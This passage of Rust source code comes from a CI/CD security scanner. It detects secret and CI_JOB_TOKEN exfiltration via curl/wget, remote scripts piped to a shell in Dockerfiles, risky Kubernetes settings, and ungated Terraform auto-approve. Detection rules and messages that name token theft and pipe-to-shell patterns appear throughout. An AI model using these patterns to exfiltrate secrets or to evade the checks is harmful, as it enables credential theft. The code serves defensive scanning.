                !targets_gitlab || has_data_flag
            } else {
                false
            };
            gitlab_token_exfil || (has_data_flag && re.secret_env_ref.is_match(code))
        } else {
            false
        };

        if net_exfil {
            let (msg, fix) = if check_gitlab_token {
                (
                    format!(
                        "Potential `$CI_JOB_TOKEN` or secret environment exfiltration via `curl`/`wget` at {rel_path}:{line_num}"
                    ),
                    "Remove outbound `curl`/`wget` calls that send `$CI_JOB_TOKEN`, secret env vars, or `env`/`printenv` output. Restrict `CI_JOB_TOKEN` usage to authenticated `$CI_API_V4_URL` headers.".to_string(),
                )
            } else {
                (
                    format!(
                        "Potential secret environment exfiltration via `curl`/`wget` at {rel_path}:{line_num}"
                    ),
                    "Remove outbound `curl`/`wget` calls that send secret env vars or `env`/`printenv` output to external endpoints.".to_string(),
                )
            };
            findings.push(finding(
                lang,
                rel_path,
                line_num,
                "ci-secret-exfiltration",
                msg,
                fix,
            ));
        }
    }

    findings
}

struct DockerInstruction {
    line: usize,
    text: String,
    ignored: bool,
}

#[derive(Clone)]
struct StageState {
    line: usize,
    image: String,
    skip_missing_user: bool,
    user: Option<(usize, String, bool)>,
    ignored: bool,
}

fn scan_dockerfile(rel_path: &str, content: &str) -> Vec<Finding> {
    let re = regexes();
    let lang = "dockerfile";
    let mut findings = Vec::new();
    let mut stages: HashMap<String, StageState> = HashMap::new();
    let mut current: Option<StageState> = None;

    for inst in dockerfile_instructions(content) {
        let (kw, rest) = match inst.text.split_once(char::is_whitespace) {
            Some((k, r)) => (k, r.trim()),
            None => (inst.text.as_str(), ""),
        };

        if kw.eq_ignore_ascii_case("FROM") {
            let Some((image, alias)) = parse_from(rest) else {
                continue;
            };
            let lower_img = image.to_ascii_lowercase();
            let inherited = stages.get(&lower_img).cloned();

            let should_check_image = inherited.is_none()
                && lower_img != "scratch"
                && !image.starts_with('$')
                && !inst.ignored;
            if let Some(reason) = should_check_image
                .then(|| unpinned_image_reason(image))
                .flatten()
            {
                findings.push(finding(
                    lang,
                    rel_path,
                    inst.line,
                    image,
                    format!("Unpinned base image `{image}` ({reason}) at {rel_path}:{line}", line = inst.line),
                    format!(
                        "Pin `{image}` to an immutable version tag or digest (e.g. `FROM <image>:<version>` or `FROM <image>@sha256:<digest>`)."
                    ),
                ));
            }

            let skip_missing_user = inherited.as_ref().is_some_and(|s| s.skip_missing_user)
                || lower_img == "scratch"
                || lower_img.contains(":nonroot");
            let user = inherited.and_then(|s| s.user);
            let state = StageState {
                line: inst.line,
                image: image.to_string(),
                skip_missing_user,
                user,
                ignored: inst.ignored,
            };
            if let Some(name) = alias {
                stages.insert(name.to_ascii_lowercase(), state.clone());
            }
            current = Some(state);
        } else if kw.eq_ignore_ascii_case("USER") {
            if let Some(stage) = current.as_mut() {
                stage.user = Some((inst.line, rest.to_string(), inst.ignored));
            }
        } else if kw.eq_ignore_ascii_case("RUN") {
            if inst.ignored {
                continue;
            }
            if has_remote_pipe_shell(rest, &re.remote_pipe_shell) {
                findings.push(finding(
                    lang,
                    rel_path,
                    inst.line,
                    "remote-pipe-shell",
                    format!("Remote script piped directly to a shell in `RUN` at {rel_path}:{line}", line = inst.line),
                    "Download the file, verify its SHA-256 checksum (or install a pinned OS/language package), and avoid piping `curl`/`wget` directly into `sh`/`bash`.".to_string(),
                ));
            }
            if re.chmod_777.is_match(rest) {
                findings.push(finding(
                    lang,
                    rel_path,
                    inst.line,
                    "chmod-777",
                    format!("World-writable permissions (`chmod 777`) in `RUN` at {rel_path}:{line}", line = inst.line),
                    "Replace `chmod 777` with least-privilege permissions (such as `chmod 755` for directories/executables or `chmod 644` for data files) owned by the non-root runtime user.".to_string(),
                ));
            }
        } else if kw.eq_ignore_ascii_case("ADD")
            && !inst.ignored
            && re.add_remote_url.is_match(&inst.text)
        {
            findings.push(finding(
                lang,
                rel_path,
                inst.line,
                "add-remote-url",
                format!("Remote URL fetched with `ADD` at {rel_path}:{line}", line = inst.line),
                "Replace `ADD http(s)://...` with `RUN curl -fsSL ... -o ...` and verify the downloaded file's SHA-256 checksum, or `COPY` a vendored artifact from the build context.".to_string(),
            ));
        }
    }

    if let Some(final_stage) = current {
        match final_stage.user {
            Some((line, spec, ignored)) if !ignored && is_root_user(&spec) => {
                findings.push(finding(
                    lang,
                    rel_path,
                    line,
                    &format!("USER {spec}"),
                    format!("Final Dockerfile stage runs as root (`USER {spec}`) at {rel_path}:{line}"),
                    "Create a dedicated unprivileged user and switch to it with `USER <non-root-user>` (or numeric UID >= 1000) in the final stage.".to_string(),
                ));
            }
            None if !final_stage.skip_missing_user && !final_stage.ignored => {
                findings.push(finding(
                    lang,
                    rel_path,
                    final_stage.line,
                    "missing-user",
                    format!(
                        "Final Dockerfile stage (`{}`) is missing a non-root `USER` instruction at {rel_path}:{}",
                        final_stage.image, final_stage.line
                    ),
                    "Add an unprivileged `USER <non-root-user>` instruction (or use a `:nonroot` / `scratch` base image) in the final stage.".to_string(),
                ));
            }
            _ => {}
        }
    }

    findings
}

fn dockerfile_instructions(content: &str) -> Vec<DockerInstruction> {
    let mut out = Vec::new();
    let mut buf = String::new();
    let mut start_line = 0usize;
    let mut ignored = false;

    for (idx, raw) in content.lines().enumerate() {
        let trimmed = raw.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') {
            continue;
        }
        if buf.is_empty() {
            start_line = idx + 1;
            ignored = false;
        }
        if crate::secrets::has_inline_ignore(raw) {
            ignored = true;
        }
        if let Some(without_cont) = raw.trim_end().strip_suffix('\\') {
            if !buf.is_empty() {
                buf.push(' ');
            }
            buf.push_str(without_cont.trim());
        } else {
            if !buf.is_empty() {
                buf.push(' ');
            }
            buf.push_str(trimmed);
            out.push(DockerInstruction {
                line: start_line,
                text: std::mem::take(&mut buf),
                ignored,
            });
        }
    }
    if !buf.is_empty() {
        out.push(DockerInstruction {
            line: start_line,
            text: buf,
            ignored,
        });
    }
    out
}

fn parse_from(rest: &str) -> Option<(&str, Option<&str>)> {
    let mut parts = rest.split_whitespace();
    let image = loop {
        let tok = parts.next()?;
        if !tok.starts_with("--") {
            break tok;
        }
    };
    let alias = match (parts.next(), parts.next()) {
        (Some(as_kw), Some(name)) if as_kw.eq_ignore_ascii_case("AS") => Some(name),
        _ => None,
    };
    Some((image, alias))
}

fn unpinned_image_reason(image: &str) -> Option<&'static str> {
    if image.to_ascii_lowercase().contains("@sha256:") {
        return None;
    }
    let name_part = image.rsplit('/').next().unwrap_or(image);
    match name_part.split_once(':') {
        Some((_, "")) => Some("untagged"),
        Some((_, tag)) if tag.eq_ignore_ascii_case("latest") => Some("latest"),
        Some(_) => None,
        None => Some("untagged"),
    }
}

fn is_root_user(spec: &str) -> bool {
    let cleaned = strip_quotes(spec);
    let user = cleaned.split(':').next().unwrap_or(cleaned).trim();
    user.eq_ignore_ascii_case("root") || user == "0"
}

pub(crate) fn has_k8s_markers(content: &str) -> bool {
    let mut has_api_version = false;
    let mut has_kind = false;
    for raw in content.lines() {
        if raw.starts_with("apiVersion:") {
            has_api_version = true;
        } else if raw.starts_with("kind:") {
            has_kind = true;
        }
        if has_api_version && has_kind {
            return true;
        }
    }
    false
}

fn scan_kubernetes(rel_path: &str, content: &str) -> Vec<Finding> {
    let re = regexes();
    let lang = "kubernetes";
    let mut findings = Vec::new();
    let mut current_kind: Option<String> = None;
    let mut rbac_list: Option<(&'static str, usize)> = None;
    let mut cap_indent: Option<usize> = None;
    let mut cap_add_list: Option<usize> = None;

    for (idx, raw) in content.lines().enumerate() {
        let line_num = idx + 1;
        let ignored = crate::secrets::has_inline_ignore(raw);
        let code = strip_yaml_comment(raw);
        let trimmed = code.trim();
        if trimmed.is_empty() {
            continue;
        }
        if trimmed == "---" {
            current_kind = None;
            rbac_list = None;
            cap_indent = None;
            cap_add_list = None;
            continue;
        }

        let indent = leading_spaces(raw);
        if let Some((key, min_item_indent)) = rbac_list {
            let list_item = (indent >= min_item_indent)
                .then(|| strip_yaml_list_marker(trimmed))
                .flatten();
            if let Some(item) = list_item {
                if !ignored && strip_quotes(item) == "*" {
                    findings.push(finding(
                        lang,
                        rel_path,
                        line_num,
                        &format!("{key}: *"),
                        format!("Wildcard RBAC `{key}: *` grants unrestricted permissions at {rel_path}:{line_num}"),
                        format!("Replace wildcard `*` in `{key}` with the explicit minimal list required by this role."),
                    ));
                }
                continue;
            }
            rbac_list = None;
        }

        if let Some(min_item_indent) = cap_add_list {
            let list_item = (indent >= min_item_indent)
                .then(|| strip_yaml_list_marker(trimmed))
                .flatten();
            if let Some(item) = list_item {
                let cap = strip_quotes(item).to_ascii_uppercase();
                if !ignored && is_dangerous_capability(&cap) {
                    findings.push(finding(
                        lang,
                        rel_path,
                        line_num,
                        &format!("capabilities.add: {cap}"),
                        format!("Container adds dangerous Linux capability `{cap}` at {rel_path}:{line_num}"),
                        format!("Drop all capabilities (`drop: [\"ALL\"]`) and avoid adding `{cap}`; grant only the minimal capability required."),
                    ));
                }
                continue;
            }
            cap_add_list = None;
        }

        if cap_indent.is_some_and(|ci| indent <= ci) {
            cap_indent = None;
        }

        if let Some(kind_val) = code.strip_prefix("kind:") {
            current_kind = Some(strip_quotes(kind_val).to_string());
            continue;
        }

        let is_rbac = matches!(current_kind.as_deref(), Some("Role" | "ClusterRole"));
        if let Some(caps) = is_rbac.then(|| re.k8s_rbac_key.captures(code)).flatten() {
            let key = match &caps[2] {
                "apiGroups" => "apiGroups",
                "verbs" => "verbs",
                _ => "resources",
            };
            let rhs = caps[3].trim();
            if rhs.is_empty() {
                let min_item_indent = if caps.get(1).is_some() {
                    indent + 1
                } else {
                    indent
                };
                rbac_list = Some((key, min_item_indent));
            } else if !ignored && has_wildcard_in_flow_value(rhs) {
                findings.push(finding(
                    lang,
                    rel_path,
                    line_num,
                    &format!("{key}: *"),
                    format!("Wildcard RBAC `{key}: *` grants unrestricted permissions at {rel_path}:{line_num}"),
                    format!("Replace wildcard `*` in `{key}` with the explicit minimal list required by this role."),
                ));
            }
            continue;
        }

        let is_data_kind = matches!(current_kind.as_deref(), Some("ConfigMap" | "Secret"));
        if !is_data_kind
            && let Some(caps) = re.k8s_capabilities.captures(code)
        {
            if caps[1].trim().is_empty() {
                cap_indent = Some(indent);
            }
            continue;
        }

        if cap_indent.is_some()
            && let Some(caps) = re.k8s_cap_add.captures(code)
        {
            let rhs = caps[1].trim();
            if rhs.is_empty() {
                cap_add_list = Some(indent);
            } else if !ignored {
                for item in flow_list_items(rhs) {
                    let cap = item.to_ascii_uppercase();
                    if is_dangerous_capability(&cap) {
                        findings.push(finding(
                            lang,
                            rel_path,
                            line_num,
                            &format!("capabilities.add: {cap}"),
                            format!("Container adds dangerous Linux capability `{cap}` at {rel_path}:{line_num}"),
                            format!("Drop all capabilities (`drop: [\"ALL\"]`) and avoid adding `{cap}`; grant only the minimal capability required."),
                        ));
                    }
                }
            }
            continue;
        }

        if ignored {
            continue;
        }

        if re.k8s_privileged.is_match(code) {
            findings.push(finding(
                lang,
                rel_path,
                line_num,
                "privileged",
                format!("Container sets `privileged: true` at {rel_path}:{line_num}"),
                "Set `privileged: false` and grant only the specific Linux capabilities required via `securityContext.capabilities.add`.".to_string(),
            ));
        } else if re.k8s_allow_priv_esc.is_match(code) {
            findings.push(finding(
                lang,
                rel_path,
                line_num,
                "allowPrivilegeEscalation",
                format!("Container sets `allowPrivilegeEscalation: true` at {rel_path}:{line_num}"),
                "Set `securityContext.allowPrivilegeEscalation: false`.".to_string(),
            ));
        } else if re.k8s_run_as_user_zero.is_match(code) {
            findings.push(finding(
                lang,
                rel_path,
                line_num,
                "runAsUser: 0",
                format!("Container sets `runAsUser: 0` (root) at {rel_path}:{line_num}"),
                "Set `runAsNonRoot: true` and a non-zero `runAsUser` (for example `10001`).".to_string(),
            ));
        } else if let Some(caps) = re.k8s_host_flag.captures(code) {
            let key = &caps[1];
            findings.push(finding(
                lang,
                rel_path,
                line_num,
                key,
                format!("Pod enables `{key}: true` at {rel_path}:{line_num}"),
                format!("Remove `{key}: true` or set `{key}: false` to preserve pod namespace isolation."),
            ));
        } else if let Some(caps) = re.k8s_host_path.captures(code) {
            let rhs = caps[1].trim();
            if rhs != "null" && rhs != "~" && rhs != "{}" {
                findings.push(finding(
                    lang,
                    rel_path,
                    line_num,
                    "hostPath",
                    format!("Pod mounts a host filesystem via `hostPath` at {rel_path}:{line_num}"),
                    "Replace `hostPath` with a `PersistentVolumeClaim`, `emptyDir`, `ConfigMap`, or `Secret` volume.".to_string(),
                ));
            }
        } else if let Some(caps) = (!matches!(current_kind.as_deref(), Some("ConfigMap" | "Secret")))
            .then(|| re.k8s_image.captures(code))
            .flatten()
        {
            let image = strip_quotes(&caps[1]);
            let checkable = !image.is_empty()
                && !image.contains("{{")
                && !image.contains("}}")
                && !image.contains('$');
            if let Some(reason) = checkable.then(|| unpinned_image_reason(image)).flatten() {
                findings.push(finding(
                    lang,
                    rel_path,
                    line_num,
                    image,
                    format!("Unpinned container image `{image}` ({reason}) at {rel_path}:{line_num}"),
                    format!(
                        "Pin `{image}` to an immutable version tag or digest (e.g. `<image>:<version>` or `<image>@sha256:<digest>`)."
                    ),
                ));
            }
        }
    }

    findings
}

fn strip_yaml_list_marker(trimmed: &str) -> Option<&str> {
    let rest = trimmed.strip_prefix('-')?;
    if rest.is_empty() {
        Some("")
    } else if rest.bytes().next().is_some_and(|b| b.is_ascii_whitespace()) {
        Some(rest.trim())
    } else {
        None
    }
}

fn flow_list_items(rhs: &str) -> Vec<&str> {
    if let Some(inner) = rhs.strip_prefix('[').and_then(|s| s.strip_suffix(']')) {
        inner.split(',').map(strip_quotes).collect()
    } else {
        vec![strip_quotes(rhs)]
    }
}

fn has_wildcard_in_flow_value(rhs: &str) -> bool {
    flow_list_items(rhs).into_iter().any(|item| item == "*")
}

fn is_dangerous_capability(cap: &str) -> bool {
    matches!(
        cap,
        "ALL" | "SYS_ADMIN" | "NET_ADMIN" | "SYS_PTRACE" | "DAC_OVERRIDE" | "SYS_MODULE"
    )
}

fn newly_added_matches(old_content: &str, new_content: &str, pattern: &Regex) -> Vec<usize> {
    let mut old_contexts: HashMap<String, usize> = HashMap::new();
    let mut old_count = 0usize;
    let mut prev = String::new();
    for raw in old_content.lines() {
        let code = strip_yaml_comment(raw).trim();
        if code.is_empty() {
            continue;
        }
        if pattern.is_match(code) {
            old_count += 1;
            *old_contexts.entry(prev.clone()).or_insert(0) += 1;
        }
        prev.clear();
        prev.push_str(code);
    }

    let mut unmatched = Vec::new();
    let mut matched = Vec::new();
    let mut new_count = 0usize;
    prev.clear();
    for (idx, raw) in new_content.lines().enumerate() {
        let code = strip_yaml_comment(raw).trim();
        if code.is_empty() {
            continue;
        }
        if pattern.is_match(code) {
            new_count += 1;
            match old_contexts.get_mut(&prev) {
                Some(c) if *c > 0 => {
                    *c -= 1;
                    matched.push(idx + 1);
                }
                _ => unmatched.push(idx + 1),
            }
        }
        prev.clear();
        prev.push_str(code);
    }

    let excess = new_count.saturating_sub(old_count);
    if excess == 0 {
        return Vec::new();
    }
    if unmatched.len() >= excess {
        unmatched.truncate(excess);
        return unmatched;
    }
    let remaining = excess - unmatched.len();
    let start = matched.len().saturating_sub(remaining);
    unmatched.extend_from_slice(&matched[start..]);
    unmatched
}

fn is_label_line(code: &str) -> bool {
    let t = strip_yaml_list_marker(code).unwrap_or(code).trim_start();
    t.split_once(':')
        .is_some_and(|(k, _)| k.trim().eq_ignore_ascii_case("name"))
}

fn count_active_keenrule_checks(content: &str, keenrule_check: &Regex) -> usize {
    content
        .lines()
        .filter(|raw| {
            let code = strip_yaml_comment(raw).trim();
            !code.is_empty() && !is_label_line(code) && keenrule_check.is_match(code)
        })
        .count()
}

fn commented_keenrule_check_lines(content: &str, keenrule_check: &Regex) -> Vec<usize> {
    content
        .lines()
        .enumerate()
        .filter_map(|(idx, raw)| {
            let trimmed = raw.trim_start();
            let comment = trimmed.strip_prefix('#')?;
            keenrule_check.is_match(comment).then_some(idx + 1)
        })
        .collect()
}

fn count_commented_keenrule_checks(content: &str, keenrule_check: &Regex) -> usize {
    commented_keenrule_check_lines(content, keenrule_check).len()
}

struct TfRegexes {
    gha_pr: Regex,
    gha_pr_target: Regex,
    gha_event_eq: Regex,
    gha_event_neq: Regex,
    gitlab_mr_event: Regex,
    gitlab_merge_requests: Regex,
    inline_when_never: Regex,
}

fn tf_regexes() -> &'static TfRegexes {
    static RE: OnceLock<TfRegexes> = OnceLock::new();
    RE.get_or_init(|| {
        let compile = |p: &str| Regex::new(p).expect("built-in terraform ci_sec regex must compile");
        TfRegexes {
            gha_pr: compile(r"\bpull_request\b"),
            gha_pr_target: compile(r"\bpull_request_target\b"),
            gha_event_eq: compile(
                r#"(?i)^(?:github\.event_name\s*==\s*['"]([a-z0-9_]+)['"]|['"]([a-z0-9_]+)['"]\s*==\s*github\.event_name)$"#,
            ),
            gha_event_neq: compile(
                r#"(?i)^(?:github\.event_name\s*!=\s*['"]([a-z0-9_]+)['"]|['"]([a-z0-9_]+)['"]\s*!=\s*github\.event_name)$"#,
            ),
            gitlab_mr_event: compile(r"\bmerge_request_event\b"),
            gitlab_merge_requests: compile(r"\bmerge_requests\b"),
            inline_when_never: compile(r#"(?i)(?:^|[^\w])when\s*:\s*['"]?never['"]?(?:\s*[,}]|$)"#),
        }
    })
}

#[derive(Default)]
struct TfJobState {
    has_environment: bool,
    has_pr_trigger: bool,
    has_own_rules_or_only: bool,
    if_expr: Option<String>,
}

struct TfApplyHit {
    line: usize,
    tool: &'static str,
    job_idx: Option<usize>,
    step_idx: Option<usize>,
}

struct YamlMapping<'a> {
    is_list: bool,
    key_col: usize,
    key: &'a str,
    rhs: &'a str,
}

struct GitLabRuleItem {
    target_job: Option<usize>,
    prop_col: Option<usize>,
    is_mr: bool,
    is_when_never: bool,
}

#[derive(Clone, Copy, PartialEq, Eq)]
enum ScalarMode {
    Literal,
    Folded,
    PlainScalar,
}

struct BlockScalarState {
    indent: usize,
    mode: ScalarMode,
    header_ignored: bool,
    job_idx: Option<usize>,
    step_idx: Option<usize>,
    buf: String,
    start_line: usize,
    ignored: bool,
    heredoc_end: Option<String>,
    open_quote: Option<char>,
}

impl BlockScalarState {
    fn new(
        indent: usize,
        mode: ScalarMode,
        header_ignored: bool,
        job_idx: Option<usize>,
        step_idx: Option<usize>,
    ) -> Self {
        Self {
            indent,
            mode,
            header_ignored,
            job_idx,
            step_idx,
            buf: String::new(),
            start_line: 0,
            ignored: false,
            heredoc_end: None,
            open_quote: None,
        }
    }

    fn start(
        line_num: usize,
        indent: usize,
        rhs: &str,
        ignored: bool,
        allow_empty_plain: bool,
        job_idx: Option<usize>,
        step_idx: Option<usize>,
    ) -> Option<Self> {
        if rhs.is_empty() {
            return allow_empty_plain
                .then(|| Self::new(indent, ScalarMode::PlainScalar, ignored, job_idx, step_idx));
        }
        if is_yaml_block_scalar(rhs) {
            let mode = if rhs.starts_with('>') {
                ScalarMode::Folded
            } else {
                ScalarMode::Literal
            };
            return Some(Self::new(indent, mode, ignored, job_idx, step_idx));
        }
        let mut st = Self::new(indent, ScalarMode::PlainScalar, false, job_idx, step_idx);
        st.start_line = line_num;
        st.ignored = ignored;
        let first = if rhs.starts_with(['"', '\'']) {
            st.open_quote = open_yaml_quote(rhs);
            rhs
        } else {
            rhs.strip_suffix('\\').unwrap_or(rhs).trim_end()
        };
        st.buf.push_str(first);
        Some(st)
    }

    fn push_line(&mut self, line_num: usize, raw: &str, ignored: bool, hits: &mut Vec<TfApplyHit>) {
        if self.mode == ScalarMode::Literal
            && let Some(ref delim) = self.heredoc_end
        {
            if raw.trim() == delim {
                self.heredoc_end = None;
            }
            return;
        }

        if self.mode == ScalarMode::PlainScalar
            && let Some(q) = self.open_quote
        {
            if raw.trim().is_empty() {
                self.buf.push('\n');
                return;
            }
            self.ignored |= ignored;
            let trimmed = raw.trim();
            let (next_q, piece) = close_yaml_quote_and_strip_comment(q, trimmed);
            self.open_quote = next_q;
            if next_q.is_some() && piece.starts_with('#') {
                return;
            }
            if !self.buf.is_empty() {
                self.buf.push(' ');
            }
            self.buf.push_str(piece);
            return;
        }

        let effective = if self.mode == ScalarMode::PlainScalar {
            strip_yaml_comment(raw)
        } else {
            raw
        };
        let trimmed = effective.trim();
        if trimmed.is_empty() {
            if self.open_quote.is_some() {
                self.buf.push('\n');
            } else {
                self.flush(hits);
            }
            return;
        }
        if self.mode != ScalarMode::PlainScalar && self.open_quote.is_none() && trimmed.starts_with('#')
        {
            return;
        }
        if self.buf.is_empty() {
            self.start_line = line_num;
            self.ignored = self.header_ignored || ignored;
            if self.mode == ScalarMode::PlainScalar && trimmed.starts_with(['"', '\'']) {
                self.open_quote = open_yaml_quote(trimmed);
            }
        } else {
            self.ignored |= ignored;
        }

        match self.mode {
            ScalarMode::Folded | ScalarMode::PlainScalar => {
                let piece = if self.mode == ScalarMode::PlainScalar && self.buf.starts_with(['"', '\'']) {
                    trimmed
                } else {
                    trimmed.strip_suffix('\\').unwrap_or(trimmed).trim_end()
                };
                if !self.buf.is_empty() {
                    self.buf.push(' ');
                }
                self.buf.push_str(piece);
            }
            ScalarMode::Literal => {
                let was_quoted = self.open_quote.is_some();
                self.open_quote = update_open_quote(self.open_quote, trimmed);
                if self.open_quote.is_some() {
                    if !self.buf.is_empty() {
                        self.buf.push('\n');
                    }
                    self.buf.push_str(trimmed);
                } else if let Some(before_slash) = trimmed.strip_suffix('\\') {
                    if !self.buf.is_empty() {
                        self.buf.push(if was_quoted { '\n' } else { ' ' });
                    }
                    self.buf.push_str(before_slash.trim_end());
                } else {
                    if !self.buf.is_empty() {
                        self.buf.push(if was_quoted { '\n' } else { ' ' });
                    }
                    self.buf.push_str(trimmed);
                    let heredoc = non_shell_heredoc_delimiter(&self.buf);
                    self.flush(hits);
                    self.heredoc_end = heredoc;
                }
            }
        }
    }

    fn flush(&mut self, hits: &mut Vec<TfApplyHit>) {
        if self.buf.is_empty() {
            return;
        }
        let cmd: Cow<'_, str> = if self.mode == ScalarMode::PlainScalar {
            strip_yaml_scalar_quotes(&self.buf)
        } else {
            Cow::Borrowed(self.buf.as_str())
        };
        if !self.ignored
            && let Some(tool) = terraform_auto_approve_tool(&cmd)
        {
            hits.push(TfApplyHit {
                line: self.start_line,
                tool,
                job_idx: self.job_idx,
                step_idx: self.step_idx,
            });
        }
        self.buf.clear();
        self.start_line = 0;
        self.ignored = false;
        self.open_quote = None;
    }
}

fn step_block(
    block: &mut Option<BlockScalarState>,
    line_num: usize,
    raw: &str,
    indent: usize,
    ignored: bool,
    hits: &mut Vec<TfApplyHit>,
) -> bool {
    if let Some(b) = block.as_mut() {
        if raw.trim().is_empty() || indent > b.indent {
            b.push_line(line_num, raw, ignored, hits);
            return true;
        }
        b.flush(hits);
        *block = None;
    }
    false
}

fn emit_tf_findings(
    lang: &str,
    rel_path: &str,
    workflow_pr_trigger: bool,
    gha_triggers: Option<(bool, bool)>,
    jobs: &[TfJobState],
    step_ifs: &[Option<String>],
    hits: &[TfApplyHit],
) -> Vec<Finding> {
    let mut findings = Vec::new();
    for hit in hits {
        let job_pr = hit.job_idx.is_some_and(|id| jobs[id].has_pr_trigger);
        let job_env = hit.job_idx.is_some_and(|id| jobs[id].has_environment);
        let job_overrides_workflow = hit.job_idx.is_some_and(|id| jobs[id].has_own_rules_or_only);
        let guarded_non_pr = gha_triggers.is_some_and(|(has_pr, has_pr_target)| {
            let job_ok = hit
                .job_idx
                .and_then(|id| jobs[id].if_expr.as_deref())
                .is_some_and(|e| gha_expr_excludes_pr(e, has_pr, has_pr_target));
            let step_ok = hit
                .step_idx
                .and_then(|id| step_ifs[id].as_deref())
                .is_some_and(|e| gha_expr_excludes_pr(e, has_pr, has_pr_target));
            job_ok || step_ok
        });

        if (workflow_pr_trigger && !guarded_non_pr && !job_overrides_workflow) || job_pr {
            findings.push(finding(
                lang,
                rel_path,
                hit.line,
                "ci-terraform-auto-approve-pr",
                format!(
                    "CI workflow runs `{} apply -auto-approve` on a pull/merge request trigger at {rel_path}:{}",
                    hit.tool, hit.line
                ),
                format!(
                    "Replace `{} apply -auto-approve` with `{} plan` on pull/merge request triggers, and run apply only on protected default-branch deployments with an `environment:` gate.",
                    hit.tool, hit.tool
                ),
            ));
        } else if !job_env {
            let mut f = finding(
                lang,
                rel_path,
                hit.line,
                "ci-terraform-auto-approve-ungated",
                format!(
                    "CI job runs `{} apply -auto-approve` without a protected `environment:` gate at {rel_path}:{}",
                    hit.tool, hit.line
                ),
                format!(
                    "Add a protected `environment:` gate (GitHub/GitLab/Azure), or drop `-auto-approve` and apply a saved plan (`{} plan -out=tfplan` then `{} apply tfplan`).",
                    hit.tool, hit.tool
                ),
            );
            f.severity = Severity::Warning;
            findings.push(f);
        }
    }
    findings
}

fn scan_terraform_auto_approve(
    kind: FileKind,
    lang: &str,
    rel_path: &str,
    content: &str,
) -> Vec<Finding> {
    if !content.contains("auto-approve") {
        return Vec::new();
    }
    match kind {
        FileKind::GitHubActions => scan_gha_tf_auto_approve(lang, rel_path, content),
        FileKind::GitLabCi => scan_gitlab_tf_auto_approve(lang, rel_path, content),
        FileKind::CircleCi => scan_circleci_tf_auto_approve(lang, rel_path, content),
        FileKind::AzurePipelines => scan_azure_tf_auto_approve(lang, rel_path, content),
        FileKind::Dockerfile | FileKind::Yaml => Vec::new(),
    }
}

enum GhaIfTarget {
    Job(usize),
    Step(usize),
}

struct PendingGhaIf {
    indent: usize,
    target: GhaIfTarget,
    buf: String,
}

impl PendingGhaIf {
    fn flush(self, jobs: &mut [TfJobState], step_ifs: &mut [Option<String>]) {
        let expr = self.buf.trim();
        if expr.is_empty() {
            return;
        }
        match self.target {
            GhaIfTarget::Job(jid) => jobs[jid].if_expr = Some(expr.to_string()),
            GhaIfTarget::Step(sid) => step_ifs[sid] = Some(expr.to_string()),
        }
    }
}

fn scan_gha_tf_auto_approve(lang: &str, rel_path: &str, content: &str) -> Vec<Finding> {
    let re = tf_regexes();
    let mut on_pr = false;
    let mut on_pr_target = false;
    let mut in_on = false;
    let mut in_jobs = false;
    let mut job_indent: Option<usize> = None;
    let mut job_prop_indent: Option<usize> = None;
    let mut pending_env: Option<(usize, usize)> = None;
    let mut pending_if: Option<PendingGhaIf> = None;
    let mut steps_indent: Option<usize> = None;
    let mut step_item_indent: Option<usize> = None;
    let mut step_prop_col: Option<usize> = None;
    let mut jobs: Vec<TfJobState> = Vec::new();
    let mut current_job: Option<usize> = None;
    let mut step_ifs: Vec<Option<String>> = Vec::new();
    let mut current_step: Option<usize> = None;
    let mut block: Option<BlockScalarState> = None;
    let mut hits: Vec<TfApplyHit> = Vec::new();

    for (idx, raw) in content.lines().enumerate() {
        let line_num = idx + 1;
        let ignored = crate::secrets::has_inline_ignore(raw);
        let indent = leading_spaces(raw);

        if step_block(&mut block, line_num, raw, indent, ignored, &mut hits) {
            continue;
        }
        if let Some(ref mut pif) = pending_if {
            if raw.trim().is_empty() {
                continue;
            }
            if indent > pif.indent {
                let piece = strip_yaml_comment(raw).trim();
                if !piece.is_empty() {
                    if !pif.buf.is_empty() {
                        pif.buf.push(' ');
                    }
                    pif.buf.push_str(piece);
                }
                continue;
            }
            pending_if.take().unwrap().flush(&mut jobs, &mut step_ifs);
        }

        let code = strip_yaml_comment(raw);
        let trimmed = code.trim();
        if trimmed.is_empty() {
            continue;
        }

        if let Some((env_indent, jid)) = pending_env {
            if indent > env_indent {
                if let Some(m) = parse_yaml_mapping(raw, code, indent)
                    && !m.rhs.is_empty()
                    && is_non_empty_environment_rhs(m.rhs)
                {
                    jobs[jid].has_environment = true;
                    pending_env = None;
                }
                continue;
            }
            pending_env = None;
        }

        if indent == 0 && !trimmed.starts_with('-') {
            in_on = false;
            in_jobs = false;
            job_indent = None;
            job_prop_indent = None;
            steps_indent = None;
            step_item_indent = None;
            step_prop_col = None;
            current_job = None;
            current_step = None;
        }
        if steps_indent.is_some_and(|si| indent < si || (indent == si && !trimmed.starts_with('-')))
        {
            steps_indent = None;
            step_item_indent = None;
            step_prop_col = None;
            current_step = None;
        }

        let Some(m) = parse_yaml_mapping(raw, code, indent) else {
            if in_on {
                on_pr |= re.gha_pr.is_match(trimmed);
                on_pr_target |= re.gha_pr_target.is_match(trimmed);
            } else if steps_indent.is_some() && trimmed == "-" {
                let item_indent = *step_item_indent.get_or_insert(indent);
                if indent == item_indent {
                    step_ifs.push(None);
                    current_step = Some(step_ifs.len() - 1);
                    step_prop_col = None;
                }
            }
            continue;
        };

        if indent == 0 && !m.is_list {
            if m.key == "on" {
                if m.rhs.is_empty() {
                    in_on = true;
                } else {
                    on_pr |= re.gha_pr.is_match(m.rhs);
                    on_pr_target |= re.gha_pr_target.is_match(m.rhs);
                }
                continue;
            }
            if m.key == "jobs" {
                in_jobs = true;
                continue;
            }
        }
        if in_on {
            on_pr |= re.gha_pr.is_match(trimmed);
            on_pr_target |= re.gha_pr_target.is_match(trimmed);
            continue;
        }
        if in_jobs && !m.is_list {
            if job_indent.is_none() && indent > 0 {
                job_indent = Some(indent);
            }
            if job_indent == Some(indent) {
                jobs.push(TfJobState::default());
                current_job = Some(jobs.len() - 1);
                job_prop_indent = None;
                steps_indent = None;
                step_item_indent = None;
                step_prop_col = None;
                current_step = None;
                continue;
            }
            if let Some(jid) = current_job
                && job_indent.is_some_and(|ji| indent > ji)
            {
                if job_prop_indent.is_none() {
                    job_prop_indent = Some(indent);
                }
                if job_prop_indent == Some(indent) {
                    match m.key {
                        "environment" if m.rhs.is_empty() => {
                            pending_env = Some((indent, jid));
                        }
                        "environment" if is_non_empty_environment_rhs(m.rhs) => {
                            jobs[jid].has_environment = true;
                        }
                        "if" => {
                            let init = if m.rhs.is_empty() || is_yaml_block_scalar(m.rhs) {
